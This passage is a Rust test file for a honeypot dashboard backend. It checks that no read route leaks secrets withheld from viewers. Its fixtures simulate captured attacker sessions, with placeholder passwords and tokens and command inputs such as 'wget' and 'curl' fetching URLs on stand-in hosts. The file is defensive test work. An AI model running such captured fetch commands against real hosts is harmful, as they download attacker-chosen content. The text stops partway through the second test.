//! Every read route, as a viewer, over stored documents that hold secrets in
//! every place one can stand.
//!
//! The routes come from the published contract, so a new one is walked without
//! being listed here. Elasticsearch is a stub that answers whatever it is asked
//! with the planted documents: as search hits, as single documents and as the
//! buckets of every aggregation, keyed by what the documents hold in the field
//! the aggregation asks for. Nothing that is withheld from a viewer (`hush`) may leave
//! the backend, on any route; that the documents themselves do is checked too
//! (`marigold`), because a walk over empty answers would prove nothing.

use std::collections::BTreeSet;
use std::sync::Arc;
use std::time::Duration;

use axum::body::Body;
use axum::http::{Request, StatusCode};
use axum::Router;
use futures::StreamExt;
use serde_json::{json, Value};
use tower::ServiceExt;

use crate::trust::testkit::Signer;
use crate::trust::{AssertionMode, Rotating, Trust};
use crate::{audit, config_history, es, obs, AppState};

const BFF: &str = "bff-token-for-tests-0123456789abcdef";
const TOKEN_ID: &str = "hushtoken0123456789abcdef";
/// A minted token that has not fired: only other sources name it.
const VEILED: &str = "veiledtoken0123456789abcd";
/// Under the zone of the DNS tokens, without being a minted one.
const ZONE: &str = "dns.canary.test";

/// The documents of sources other than a firing that name a token.
fn elsewhere() -> Vec<Value> {
    let (path, host) = (format!("/x/{VEILED}/a.gif"), format!("{VEILED}.{ZONE}"));
    let url = format!("https://canary.test{path}");
    let document = |index: &str, id: &str, sensor: &str, fields: Value| {
        let mut source = json!({"@timestamp": "2026-12-01T10:00:00.000Z", "event": {"sensor": sensor, "kind": "event", "id": id},
            "source": {"ip": "192.0.2.7"}, "note": "marigold"});
        source.as_object_mut().unwrap().extend(fields.as_object().unwrap().clone());
        json!({"_index": index, "_id": id, "_source": source, "sort": [1, id]})
    };
    vec![
        document("traefik-v1-2026.12.01", "proxy", "traefik", json!({
            "url": {"path": path, "domain": host, "original": url}, "http": {"request": {"referrer": url}}, "user_agent": {"original": format!("marigold {VEILED}")},
        })),
        document("suricata-v2-2026.12.01", "wire", "suricata", json!({
            "dns": {"question": {"name": host.to_ascii_uppercase()}},
            "suricata": {"http": {"url": path, "hostname": "canary.test"}, "alert": {"signature": format!("marigold {VEILED}")}},
        })),
        document("zeek-v1-2026.12.01", "names", "zeek", json!({"zeek": {"query": format!("ab12.g12.{host}"), "uri": path}})),
        document("honeypot-v2-2026.12.01", "typed", "cowrie", json!({"honeypot": {
            "sensor": "cowrie", "src_ip": "192.0.2.7", "session": "s-typed", "eventid": "cowrie.command.input",
            "input": format!("wget {url}; ping never-minted.{ZONE}"), "payload_printable": format!("GET {path} HTTP/1.1\r\nHost: {host}"),
            "path": path, "message": format!("CMD: curl {url}"),
        }, "process": {"command_line": format!("curl {url}")}})),
    ]
}

/// What a viewer's answer names a token with, if it does.
/// Our address and name, and the hash of the connection to it.
const OURS: &str = "203.0.113.7";
const OUR_NAME: &str = "decoy.example";

const NETWORK_INDEX: &str = "suricata-v2-2026.12.01";

fn flow() -> String {
    crate::flow_ids::hash(b"hash of both of them")
}

/// An alert of the network sensor on a port that messages arrive on, and a
/// session that names us in every way.
fn of_ours() -> Vec<Value> {
    let document = |id: &str, sensor: &str, fields: Value| {
        let mut source = json!({"@timestamp": "2026-12-01T10:00:00.000Z", "event": {"sensor": sensor, "kind": "event", "id": id}, "source": {"ip": "192.0.2.7", "port": 40012},
            "network": {"community_id": flow()}, "note": "marigold"});
        source.as_object_mut().unwrap().extend(fields.as_object().unwrap().clone());
        let index = if sensor == "suricata" { NETWORK_INDEX } else { "honeypot-v2-2026.12.01" };
        json!({"_index": index, "_id": id, "_source": source, "sort": [1, id]})
    };
    vec![
        document("message-alert", "suricata", json!({
            "destination": {"ip": OURS, "port": 5070, "domain": "hush-r"}, "url": {"path": "/hush-s", "original": "/hush-s"}, "user_agent": {"original": "hush-t"}, "message": "hush-u",
            "suricata": {"eve": {"event_type": "alert", "proto": "TCP", "src_ip": "192.0.2.7", "src_port": 40012, "dest_ip": OURS, "dest_port": 5070, "community_id": flow(),
                "alert": {"signature": "marigold rule", "severity": 2, "category": "marigold"}, "payload": coded(b"hush-v of a visitor"), "payload_printable": "hush-w",
                "packet": coded(&[&[0x45, 0][..], &[203, 0, 113, 7], b"hush-x"].concat()),
                "http": {"url": "/hush-y", "http_method": "POST", "http_request_body_printable": "hush-z", "http_response_body_printable": "hush-0"}}},
        })),
        document("answer-alert", "suricata", json!({
            "source": {"ip": OURS, "port": 5070}, "destination": {"ip": "192.0.2.7", "port": 40012},
            "suricata": {"eve": {"event_type": "alert", "proto": "TCP", "alert": {"signature": "marigold answer"}, "http": {"http_response_body_printable": "hush-1"}}},
        })),
        document("to-us", "cowrie", json!({
            "destination": {"ip": OURS, "port": 22},
            "honeypot": {"sensor": "cowrie", "src_ip": "192.0.2.7", "dst_ip": OURS, "session": "s-to-us", "eventid": "cowrie.command.input", "wire_community_id": flow(),
                "input": format!("wget http://{OURS}/marigold; ping 203-0-113-7.dyn.example.net; ping www.{OUR_NAME}; curl http://3405803783/a"), "message": format!("CMD: marigold ::ffff:{OURS}"),
                "canonical_command": format!("wget http://{OURS}/marigold"), "headers": {"Host": format!("{OUR_NAME}:443")}, "payload_printable": format!("Host: {OURS}")},
        })),
    ]
}

/// Where a text says who we are.
fn names_us(text: &str) -> Option<usize> {
    let lower = text.to_ascii_lowercase();
    let flow = flow().to_ascii_lowercase();
    [OURS, OUR_NAME, "203-0-113-7", "3405803783", flow.as_str(), &flow.replace('/', "\\/")].iter().filter_map(|ours| lower.find(ours)).min()
}

fn known_as_ours() -> crate::dashboard::SelfIpsOverride {
    crate::own_addresses::override_domains(&[OUR_NAME]);
    crate::dashboard::override_self_ips(OURS)
}

fn names_a_token(text: &str) -> Option<usize> {
    let lower = text.to_ascii_lowercase();
    ["hush", "veiledtoken", "never-minted."].iter().filter_map(|secret| lower.find(secret)).min()
}

fn planted() -> Vec<Value> {
    let event = |id: &str, sensor: &str, honeypot: Value| {
        let mut source = json!({
            "@timestamp": "2026-12-01T10:00:00.000Z", "event": {"sensor": sensor, "kind": "event", "id": id}, "source": {"ip": "192.0.2.7"},
            "note": "marigold", "honeypot": honeypot,
        });
        source["honeypot"]["sensor"] = json!(sensor);
        source["honeypot"]["src_ip"] = json!("192.0.2.7");
        source["honeypot"]["session"] = json!(format!("s-{id}"));
        json!({"_index": "honeypot-v2-2026.12.01", "_id": id, "_source": source, "sort": [1, id]})
    };
    let mut login = event("login", "cowrie", json!({
        "eventid": "cowrie.login.failed", "username": "marigold", "password": "hush-a", "canonical_user": "marigold", "canonical_pass": "hush-a",
        "message": "login attempt [marigold/hush-a] failed",
    }));
    login["_source"]["user"] = json!({"name": "marigold", "password": "hush-a"});
    let request = json!({
        "eventid": "http.request", "method": "POST", "path": "/marigold", "username": "marigold", "password": "hush-b",
        "headers": {"Authorization": "Basic hush-c", "Cookie": "sid=hush-d", "Accept": "marigold", "X-Api-Key": "hush-o"},
        "content": "hush-p",
        "body": "user=marigold&password=hush-e&next=%2F", "query": "token=hush-f", "form": {"session_id": "hush-g", "comment": "marigold"},
        "canonical_shasum": "a".repeat(64), "shasum": "a".repeat(64), "canonical_pass": "hush-n",
    });
    let mut declared = request.clone();
    declared["credential_status"] = json!("extracted");
    let mut transport = event("transport", "zeek", json!({}));
    transport["_source"]["zeek"] = json!({"user": "marigold", "password": "hush-h"});
    vec![
        login,
        event("request", "http-honeypot", request),
        event("declared", "another-decoy", declared),
        event("log-line", "syslog", json!({
            "event": "message", "content": "<134>1 2026-12-01T10:00:00Z host.example app 1 ID1 - user marigold, word hush-q", "content_bytes": 76,
            "format": "rfc5424", "framing": "octet counting", "port": 514, "size": 76, "src_port": 40011, "persona_id": "marigold",
        })),
        transport,
        event("sip", "dionaea", json!({"credentials": {"username": "marigold", "password": "hush-i"}, "data": {"from": {"uri": {"user": "marigold", "password": "hush-j"}}}})),
        event("web-body", "elasticpot", json!({"eventid": "elasticpot.attack", "request": "POST", "url": "/_search", "payload": "{\"script\": \"readable body\", \"password\": \"hush-2\"}"})),
        event("broker", "some-broker", json!({"proto": "mqtt", "topic": "marigold", "payload": "hush-4 of a message"})),
        event("firing", "canarytokens", json!({
            "token": TOKEN_ID, "token_type": "web", "memo": "hush-note of the token", "payload": "hush-3", "manage_url": format!("https://canary.test/manage?token={TOKEN_ID}&auth=hush-k"),
            "additional_data": {"location": format!("https://canary.test/{TOKEN_ID}/x.gif")},
        })),
        json!({"_index": "attackers-v1", "_id": "identity", "sort": [1, "identity"], "_source": {
            "id": "identity", "ip": "192.0.2.7", "ips": ["192.0.2.7"], "credentials": ["marigold / hush-l"], "note": "marigold",
            "indicators": [{"kind": "password", "value": "hush-m"}, {"kind": "ip", "value": "192.0.2.7"}],
        }}),
    ]
    .into_iter()
    .chain(elsewhere())
    .chain(of_ours())
    .collect()
}

/// One record of each store a finding is read from. They name the firing and
/// the login, and their free texts name a token.
fn findings() -> Vec<Value> {
    let url = format!("https://canary.test/x/{VEILED}/a.gif");
    let record = |index: &str, id: &str, fields: Value| {
        let mut source = json!({"@timestamp": "2026-12-01T10:00:00.000Z", "note": "marigold"});
        source.as_object_mut().unwrap().extend(fields.as_object().unwrap().clone());
        json!({"_index": index, "_id": id, "_source": source, "sort": [1, id]})
    };
    vec![
        record("llm-analysis", "session-analysis", json!({"analysis_id": "analysis", "doc_type": "session", "session_id": "s-login", "src_ip": "192.0.2.7", "severity": "high",
            "summary": format!("marigold sets the password to typed-word and fetches {url}"), "intent": "payload-deployment", "event_ids": ["firing", "login"], "iocs": [url]})),
        record("apiary-detections-v1", "detection", json!({"rule": {"id": "rule", "title": format!("marigold {url}"), "description": format!("marigold {VEILED}.{ZONE}"), "level": "high"},
            "event": {"id": "firing", "index": "honeypot-v2-2026.12.01", "sensor": "canarytokens"}, "source": {"ip": "192.0.2.7"}})),
        record("agent-intrusion-campaigns", "agent", json!({"start": "2026-12-01T10:00:00.000Z", "end": "2026-12-01T10:00:00.000Z", "severity": "high", "matched_categories": ["marigold"],
            "correlation_identifiers": ["ip:192.0.2.7", format!("token:{TOKEN_ID}")], "event_count": 2,
            "events": [{"event_id": "firing", "matched_rules": [{"rule": "marigold", "reason": format!("marigold {url}")}]}, {"event_id": "login"}]})),
        record("ml-anomalies", "anomaly", json!({"source_event_id": "firing", "src_ip": "192.0.2.7", "sensor": "canarytokens", "severity": "high", "explanation": format!("marigold {url}")})),
        record("campaigns-v1", "192.0.2.0/24", json!({"cidr": "192.0.2.0/24", "score": 71, "events": 2, "unique_ips": 1, "sensors": ["canarytokens"], "explanation": format!("marigold {VEILED}.{ZONE}"),
            "first": "2026-12-01T00:00:00.000Z", "last": "2026-12-02T00:00:00.000Z"})),
        record("dashboard-alert-state-v1", "llm-analysis:flagged:analysis", json!({"Key": "llm-analysis:flagged:analysis", "Kind": "llm-analysis.flagged", "Message": format!("marigold {url}"),
            "Title": format!("marigold {url}"), "Reason": format!("marigold {VEILED}.{ZONE}"), "Severity": "high", "SeverityFrom": "marigold", "Link": "/llm-analysis/analysis", "LookedUpFor": "1 x",
            "FirstSeen": "2026-12-01T10:00:00.000Z", "LastSeen": "2026-12-01T10:00:00.000Z", "Count": 1, "Acknowledged": false, "EventCount": 2, "EventCountOf": "events",
            "Refs": {"events": [{"id": "firing", "index": "x", "at": "2026-12-01T10:00:00.000Z", "sensor": "canarytokens"}, {"id": "login", "index": "x", "at": "2026-12-01T10:00:00.000Z", "sensor": "cowrie"}],
                "sensors": ["canarytokens"], "sources": ["192.0.2.7"], "sessions": ["s-login"], "records": [{"store": "llm-analysis", "id": "analysis"}],
                "facts": [{"label": "marigold", "value": format!("marigold {url}")}]}})),
    ]
}

/// The documents a request to this path finds: the finding of the store it
/// asks first, then every planted one. A search for ids finds those.
fn asked_for(path: &str, query: &Value, planted: &[Value]) -> Vec<Value> {
    let index = path.trim_start_matches('/').split('/').next().unwrap_or("");
    let own = findings().into_iter().filter(|doc| doc["_index"] == index);
    let all: Vec<Value> = own.chain(planted.iter().cloned()).collect();
    let Some(ids) = query["ids"]["values"].as_array().or_else(|| query["bool"]["filter"][0]["ids"]["values"].as_array()) else { return all };
    let named: Vec<Value> = all.iter().filter(|doc| ids.contains(&doc["_id"])).cloned().collect();
    if named.is_empty() { all } else { named }
}

/// The values a document holds in an indexed field.
fn field_values(source: &Value, field: &str) -> Vec<Value> {
    let mut found = vec![source.clone()];
    for part in field.strip_suffix(".keyword").unwrap_or(field).split('.') {
        found = found.iter().filter_map(|value| value.get(part).cloned()).collect();
    }
    found.retain(|value| !value.is_object() && !value.is_array() && !value.is_null());
    found
}

/// The sensors a query or filter clause keeps, when it names any.
fn kept_sensors(clause: &Value) -> Option<Vec<Value>> {
    clause.as_object()?;
    for kind in ["term", "terms"] {
        for field in ["event.sensor", "honeypot.sensor"] {
            if let Some(wanted) = clause[kind].get(field) {
                return Some(wanted.as_array().cloned().unwrap_or_else(|| vec![wanted.clone()]));
            }
        }
    }
    ["filter", "must"].iter().find_map(|part| {
        let inner = &clause["bool"][part];
        inner.as_array().map_or_else(|| kept_sensors(inner), |all| all.iter().find_map(kept_sensors))
    })
}

/// Whether a clause leaves out what the network sensor recorded of a message.
fn leaves_out_captures(clause: &Value) -> bool {
    let bool = &clause["bool"];
    let holds = |part: &Value, what: &dyn Fn(&Value) -> bool| part.as_array().map_or_else(|| what(part), |all| all.iter().any(what));
    let captures = crate::viewer_rule::captures();
    holds(&bool["must_not"], &|one| Some(one) == captures.as_ref()) || ["filter", "must"].iter().any(|part| !bool[*part].is_null() && holds(&bool[*part], &leaves_out_captures))
}

fn narrowed(docs: &[Value], clause: &Value) -> Vec<Value> {
    let docs: Vec<Value> = docs.iter().filter(|doc| doc["_index"] != NETWORK_INDEX || !leaves_out_captures(clause)).cloned().collect();
    let Some(sensors) = kept_sensors(clause) else { return docs };
    docs.iter().filter(|doc| sensors.contains(&doc["_source"]["event"]["sensor"])).cloned().collect()
}

/// The bucket keys Elasticsearch would make of the documents for one
/// aggregation that groups by a field.
fn keys(spec: &Value, docs: &[Value]) -> Vec<Value> {
    let fields = |spec: &Value| -> Vec<String> {
        match spec["field"].as_str() {
            Some(field) => vec![field.to_string()],
            // A script that reads fields named in its parameters.
            None => spec["script"]["params"].as_object().into_iter().flatten().filter_map(|(_, value)| value.as_str().map(String::from)).collect(),
        }
    };
    let mut out: Vec<Value> = Vec::new();
    for doc in docs {
        let source = &doc["_source"];
        let first = |field: &str| field_values(source, field).into_iter().next();
        let found: Vec<Value> = if let Some(terms) = spec["multi_terms"]["terms"].as_array() {
            let parts: Vec<Option<Value>> = terms.iter().map(|term| first(term["field"].as_str().unwrap_or(""))).collect();
            let missing = if parts.iter().all(Option::is_none) { "marigold" } else { "" };
            vec![parts.into_iter().map(|part| part.unwrap_or_else(|| json!(missing))).collect()]
        } else if let Some(sources) = spec["composite"]["sources"].as_array() {
            let mut key = serde_json::Map::new();
            for (name, source) in sources.iter().filter_map(Value::as_object).flatten() {
                if let Some(value) = first(source["terms"]["field"].as_str().unwrap_or("")) {
                    key.insert(name.clone(), value);
                }
            }
            for name in sources.iter().filter_map(Value::as_object).flat_map(|source| source.keys()) {
                key.entry(name.clone()).or_insert_with(|| json!("marigold"));
            }
            vec![Value::Object(key)]
        } else if let Some(terms) = ["terms", "significant_terms", "rare_terms"].iter().find_map(|kind| spec.get(kind)) {
            let fields = fields(terms);
            match fields.as_slice() {
                [field] => field_values(source, field),
                _ => {
                    let parts: Vec<String> = fields.iter().filter_map(|field| first(field)).filter_map(|value| value.as_str().map(String::from)).collect();
                    if parts.is_empty() || parts.len() < fields.len() { vec![] } else { vec![json!(parts.join(" / "))] }
                }
            }
        } else {
            vec![]
        };
        for key in found {
            if !out.contains(&key) {
                out.push(key);
            }
        }
    }
    out
}

/// What every requested aggregation answers: a bucket for each key the
/// documents give it (one harmless bucket when they give none), the planted
/// hits, and the same again for the aggregations inside it.
fn aggregations(asked: &Value, docs: &[Value]) -> Value {
    let hits = json!({"total": {"value": docs.len(), "relation": "eq"}, "max_score": 1, "hits": docs});
    let mut out = serde_json::Map::new();
    for (name, spec) in asked.as_object().into_iter().flatten() {
        let docs = narrowed(docs, spec.get("filter").unwrap_or(&Value::Null));
        let inner = spec.get("aggs").or_else(|| spec.get("aggregations")).map(|asked| aggregations(asked, &docs)).unwrap_or_else(|| json!({}));
        let mut keys = keys(spec, &docs);
        if keys.is_empty() {
            keys.push(json!("marigold"));
        }
        let mut answer = json!({"doc_count": 1, "value": 1, "value_as_string": "2026-12-01T10:00:00.000Z", "hits": hits, "location": {"lat": 52.5, "lon": 13.4}});
        let buckets: Vec<Value> = keys
            .into_iter()
            .map(|key| {
                let mut bucket = json!({"key": key, "key_as_string": "2026-12-01T10:00:00.000Z", "doc_count": 1});
                for (name, value) in inner.as_object().into_iter().flatten() {
                    bucket[name] = value.clone();
                    answer[name] = value.clone();
                }
                bucket
            })
            .collect();
        answer["buckets"] = Value::Array(buckets);
        out.insert(name.clone(), answer);
    }
    Value::Object(out)
}

/// Every request the stub was sent: its path and body.
type Asked = Arc<std::sync::Mutex<Vec<(String, String)>>>;

async fn stub(asked: Asked) -> String {
    let app = Router::new().fallback(move |uri: axum::http::Uri, body: String| async move {
        asked.lock().unwrap().push((uri.path().to_string(), body.clone()));
        let mut planted = planted();
        // A search that names its indices reads the network sensor's only there.
        let indices = uri.path().split('/').nth(1).unwrap_or("");
        if uri.path().ends_with("/_search") && indices.ends_with("-v1-*") && !indices.contains("suricata") {
            planted.retain(|doc| doc["_index"] != NETWORK_INDEX);
        }
        let search = |asked: &Value| {
            let docs = narrowed(&asked_for(uri.path(), &asked["query"], &planted), &asked["query"]);
            let hits = json!({"total": {"value": docs.len(), "relation": "eq"}, "max_score": 1, "hits": docs});
            json!({"took": 1, "_scroll_id": "scroll", "timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0}, "pit_id": "pit", "status": 200,
                "hits": hits, "aggregations": aggregations(asked.get("aggs").unwrap_or(&asked["aggregations"]), &docs)})
        };
        let path = uri.path();
        let one = |source: Value| json!({"_index": "stub", "_id": "stored", "found": true, "_seq_no": 1, "_primary_term": 1, "_source": source});
        let answer = if path.ends_with("/_field_caps") {
            json!({"fields": {"honeypot": {"flattened": {"type": "flattened", "searchable": true}}}})
        } else if path.ends_with("/_pit") {
            json!({"id": "pit", "succeeded": true, "_shards": {"total": 1, "successful": 1, "failed": 0}})
        } else if path.starts_with("/cowrie-ttylog-v1/") {
            let record = one(json!({"shasum": "a".repeat(64), "size_bytes": 1, "imported_at": "2026-12-01T10:00:00.000Z", "ttylog_base64": coded(&recording())}));
            json!({"hits": {"total": {"value": 1, "relation": "eq"}, "hits": [record]}})
        } else if path.starts_with("/dashboard-canarytokens-v1/") {
            let record = one(json!({"id": VEILED, "hostname": format!("{VEILED}.{ZONE}"), "token_url": format!("https://canary.test/x/{VEILED}/a.gif")}));
            json!({"timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0}, "hits": {"total": {"value": 1, "relation": "eq"}, "hits": [record]}})
        } else if path.starts_with("/dashboard-payload-bytes-v1/") {
            let bytes = format!("GET /x/{VEILED}/a.gif HTTP/1.1\r\nHost: {VEILED}.{ZONE}\r\n");
            one(json!({"data_base64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, bytes)}))
        } else if path.starts_with("/dashboard-reports-definitions-v1/_doc/") {
            one(json!({"payload": {"definitions": [{"id": "events", "name": "marigold", "template": "executive", "theme": "dark",
                "scope": {"text": format!("marigold {VEILED}")}}]}}))
        } else if path.starts_with("/reporter-metrics-v1/") {
            let record = one(json!({"updated_at": "2026-12-01T10:00:00.000Z", "reporter_metrics": {"sent": {"marigold": 1}, "last": format!("https://canary.test/x/{VEILED}/a.gif")}}));
            json!({"hits": {"total": {"value": 1, "relation": "eq"}, "hits": [record]}})
        } else if path.starts_with("/dashboard-generated-reports-v1/") {
            let title = format!("marigold https://canary.test/x/{VEILED}/a.gif");
            let record = one(json!({"id": "events", "name": title, "template": "executive", "theme": "dark", "title": title, "size_bytes": 3,
                "created_at": "2026-12-01T10:00:00.000Z", "origin": "manual", "pdf_base64": "cGRm"}));
            json!({"hits": {"total": {"value": 1, "relation": "eq"}, "hits": [record]}})
        } else if path.starts_with("/dashboard-ml-anomaly-ack-v1/") {
            json!({"_scroll_id": "scroll", "timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0},
                "hits": {"total": {"value": 0, "relation": "eq"}, "hits": []}, "aggregations": {"visible": {"doc_count": 0, "rows": {"hits": {"hits": []}}}}})
        } else if path.starts_with("/cape-analysis-v1/_doc/") {
            one(json!({"target_url": format!("marigold https://canary.test/x/{VEILED}/a.gif"), "file": {"name": format!("{VEILED}.{ZONE}")}}))
        } else if path.starts_with("/attackers-v1/") && body.contains(r#""term":{"id":"identity"}"#) {
            let entity = planted.iter().find(|doc| doc["_id"] == "identity").cloned().unwrap_or_default();
            json!({"hits": {"total": {"value": 1, "relation": "eq"}, "hits": [entity]}})
        } else if path.ends_with("/_msearch") {
            let bodies = body.lines().skip(1).step_by(2).map(|line| search(&serde_json::from_str(line).unwrap_or(Value::Null)));
            json!({"took": 1, "responses": bodies.collect::<Vec<_>>()})
        } else if path.contains("/_doc/") || path.contains("/_source/") {
            // The document whose id is asked for, or else the decoy's request.
            let id = path.rsplit('/').next().unwrap_or("");
            let own = findings().into_iter().find(|doc| path.starts_with(&format!("/{}/", doc["_index"].as_str().unwrap_or(""))));
            let mut doc = own.unwrap_or_else(|| planted.iter().find(|doc| doc["_id"] == id).unwrap_or(&planted[1]).clone());
            doc["found"] = json!(true);
            (doc["_seq_no"], doc["_primary_term"]) = (json!(1), json!(1));
            doc
        } else if path.ends_with("/_mget") {
            json!({"docs": planted.iter().cloned().map(|mut doc| { doc["found"] = json!(true); doc }).collect::<Vec<_>>()})
        } else if path.ends_with("/_count") {
            json!({"count": planted.len()})
        } else {
            let mut answer = search(&serde_json::from_str(&body).unwrap_or(Value::Null));
            answer["id"] = json!("pit");
            answer
        };
        axum::Json(answer)
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind stub");
    let url = format!("http://{}", listener.local_addr().expect("stub addr"));
    tokio::spawn(async move { axum::serve(listener, app).await.ok() });
    url
}

fn coded(bytes: &[u8]) -> String {
    base64::Engine::encode(&base64::engine::general_purpose::STANDARD, bytes)
}

/// A recording that names a token in one frame, and again echoed a few letters
/// at a time.
fn recording() -> Vec<u8> {
    let url = format!("wget https://canary.test/x/{VEILED}/a.gif\r\n");
    let frames = std::iter::once(url.as_bytes()).chain(url.as_bytes().chunks(3));
    let mut out = Vec::new();
    for frame in frames {
        for word in [3u32, 0, frame.len() as u32, 2, 1, 0] {
            out.extend(word.to_le_bytes());
        }
        out.extend(frame);
    }
    out
}

/// What the terminal of a recording shows, frame after frame.
fn played(raw: &[u8]) -> String {
    let (mut at, mut out) = (0, Vec::new());
    while at + 24 <= raw.len() {
        let length = u32::from_le_bytes(raw[at + 8..at + 12].try_into().unwrap()) as usize;
        out.extend(&raw[at + 24..at + 24 + length]);
        at += 24 + length;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Values for a path's parameters. A route takes the ones that fit it and
/// refuses the rest.
fn values(parameter: &str) -> Vec<String> {
    let mut values: Vec<String> = ["192.0.2.7", "login", "request", "declared", "firing", "identity", "events", "ip"].map(String::from).to_vec();
    values.push("a".repeat(64));
    if parameter == "kind" {
        values.extend(["username", "password", "credential", "command", "domain", "url", "fingerprint", "sandbox", "cape"].map(String::from));
        values.extend(["payload", "ghidra", "revdeck", "github-analysis", "llm-analysis", "ml-anomaly"].map(String::from));
        values.extend(crate::finding::RecordKind::ALL.iter().map(|kind| crate::finding::Kind::name(*kind).to_string()));
    }
    if parameter == "id" {
        values.extend(["ip:192.0.2.7", "sensor:cowrie", "ioc:username:marigold", "cluster:username:marigold", "session:s-login"].map(String::from));
    }
    if parameter == "sensor" {
        values = planted().iter().filter_map(|doc| doc["_source"]["event"]["sensor"].as_str().map(String::from)).collect();
    }
    if parameter == "name" {
        values = ["report.txt", "summary.json", "iocs.csv", "ml-anomalies", "llm-analysis", "agent-campaigns", "yara", "sandbox-runs", "ghidra-runs", "static-analysis", "revdeck", "cape",
            "github-analysis", "workbench-runs", "generated-reports", "report-definitions", "intelligence", "canarytokens", "dead-letters", "problem-reports"]
            .map(String::from)
            .to_vec();
    }
    values
}

/// Every concrete address of one GET operation.
fn addresses(path: &str, operation: &Value) -> BTreeSet<String> {
    let query: Vec<String> = operation["parameters"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|parameter| parameter["in"] == "query" && parameter["required"] == true)
        .map(|parameter| {
            let name = parameter["name"].as_str().unwrap();
            let value = match name {
                "kind" => "ip",
                "value" | "ip" => "192.0.2.7",
                _ => "marigold",
            };
            format!("{name}={value}")
        })
        .collect();
    let query = if query.is_empty() { String::new() } else { format!("?{}", query.join("&")) };
    // An optional choice from a list is walked once for each of its values,
    // and an optional search text once with a word every document carries.
    let choices: Vec<String> = operation["parameters"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|parameter| parameter["in"] == "query" && parameter["required"] != true)
        .flat_map(|parameter| {
            let name = parameter["name"].as_str().unwrap();
            let listed = parameter["schema"]["enum"].as_array().into_iter().flatten().filter_map(move |value| value.as_str().map(|value| format!("{name}={value}")));
            let example = match name {
                "q" => Some("q=marigold"),
                "id" => Some("id=identity"),
                "sensor" => Some("sensor=cowrie"),
                _ => None,
            };
            listed.chain(example.map(String::from))
        })
        .collect();
    let mut out = BTreeSet::from([path.to_string()]);
    while let Some(open) = out.iter().find(|address| address.contains('{')).cloned() {
        out.remove(&open);
        let (from, to) = (open.find('{').unwrap(), open.find('}').unwrap());
        for value in values(&open[from + 1..to]) {
            out.insert(format!("{}{value}{}", &open[..from], &open[to + 1..]));
        }
    }
    let chosen: Vec<String> = out
        .iter()
        .flat_map(|address| choices.iter().map({ let query = &query; move |choice| format!("{address}{query}{}{choice}", if query.is_empty() { "?" } else { "&" }) }))
        .collect();
    out.into_iter().map(|address| address + &query).chain(chosen).collect()
}

struct Walk {
    app: Router,
    signer: Signer,
    state: AppState,
    asked: Asked,
}

impl Walk {
    async fn new() -> Self {
        let asked = Asked::default();
        Walk::over(stub(asked.clone()).await, asked)
    }

    fn over(elasticsearch: String, asked: Asked) -> Self {
        let signer = Signer::generate();
        let file = |name: &str| std::env::temp_dir().join(format!("apiary-stored-documents-{}-{name}.jsonl", std::process::id()));
        let state = AppState {
            es: Arc::new(es::Es::connect(&elasticsearch).expect("client")),
            trust: Arc::new(Trust {
                bff: Some(Rotating::new(BFF.into())),
                mode: AssertionMode::Enforce,
                keys: Some(Rotating::new(signer.public())),
                dev: None,
                callers: Vec::new(),
                identity: crate::service_identity::Identity::default(),
            }),
            audit: Arc::new(audit::AuditLogger::new(file("audit"))),
            config_history: Arc::new(config_history::ConfigHistory::new(file("history"))),
            observability: Arc::new(obs::Obs::new(String::new())),
        };
        Walk { app: crate::router(state.clone()), signer, state, asked }
    }

    /// Status and text of one read. A stream is read for as long as it takes to
    /// see its first events.
    async fn get(&self, role: &str, address: &str) -> (StatusCode, String) {
        self.get_as("alice", role, address).await
    }

    async fn get_as(&self, name: &str, role: &str, address: &str) -> (StatusCode, String) {
        let path = address.split('?').next().unwrap();
        let request = Request::get(address)
            .header("x-service-token", BFF)
            .header("x-actor-assertion", self.signer.mint_as(name, role, "GET", path, chrono::Utc::now().timestamp()))
            .body(Body::empty())
            .unwrap();
        // Longer than a viewer's search may take.
        let Ok(response) = tokio::time::timeout(Duration::from_secs(20), self.app.clone().oneshot(request)).await else {
            return (StatusCode::GATEWAY_TIMEOUT, String::new());
        };
        let response = response.unwrap();
        let status = response.status();
        let mut body = response.into_body().into_data_stream();
        let mut bytes = Vec::new();
        // A stream's first event may take a poll of the index.
        let mut patience = Duration::from_secs(5);
        while let Ok(Some(Ok(chunk))) = tokio::time::timeout(patience, body.next()).await {
            bytes.extend_from_slice(&chunk);
            if String::from_utf8_lossy(&bytes).contains("data:") {
                patience = Duration::from_millis(700);
            }
            if bytes.len() > 8 << 20 {
                break;
            }
        }
        (status, String::from_utf8_lossy(&bytes).into_owned())
    }
}

/// apiary-dashboard#644: the identity page is one read, shaped as the page
/// draws it, for both roles.
#[tokio::test]
async fn the_identity_page_is_one_read_with_its_group_and_shared_signals() {
    let walk = Walk::new().await;
    for role in ["admin", "viewer"] {
        let (status, text) = walk.get(role, "/api/v1/investigate/identity/identity/page").await;
        assert_eq!(status, StatusCode::OK, "{role}: {text}");
        let page: Value = serde_json::from_str(&text).expect("json");
        assert_eq!(page["identity"]["ips"], json!(["192.0.2.7"]), "{role}: {text}");
        assert_eq!(page["identity"]["indicator_counts"]["credentials"], 1, "{role}");
        assert!(page["events"].as_array().is_some_and(|events| !events.is_empty()), "{role}: {text}");
        for part in ["members", "countries", "networks", "ports", "credentials", "commands", "payloads", "sensors"] {
            assert!(page["group"][part].is_array(), "{role}: group.{part} in {text}");
        }
        assert!(page["shared"].is_array(), "{role}: {text}");
    }
    let (status, text) = walk.get("viewer", "/api/v1/investigate/asn/AS64500/page").await;
    assert_eq!(status, StatusCode::OK, "{text}");
    let page: Value = serde_json::from_str(&text).expect("json");
    assert_eq!(page["asn"], "AS64500", "{text}");
    assert!(page["group"]["members"].is_array() && page["events"].is_array(), "{text}");
    assert_eq!(walk.get("viewer", "/api/v1/investigate/asn/nine/page").await.0, StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn no_read_route_hands_a_viewer_what_a_stored_document_withholds() {
    let _ours = known_as_ours();
    let walk = Walk::new().await;
    let document = crate::openapi::document();
    let (mut leaks, mut carried, mut answered) = (Vec::new(), BTreeSet::new(), BTreeSet::new());
    for (path, item) in document["paths"].as_object().expect("paths") {
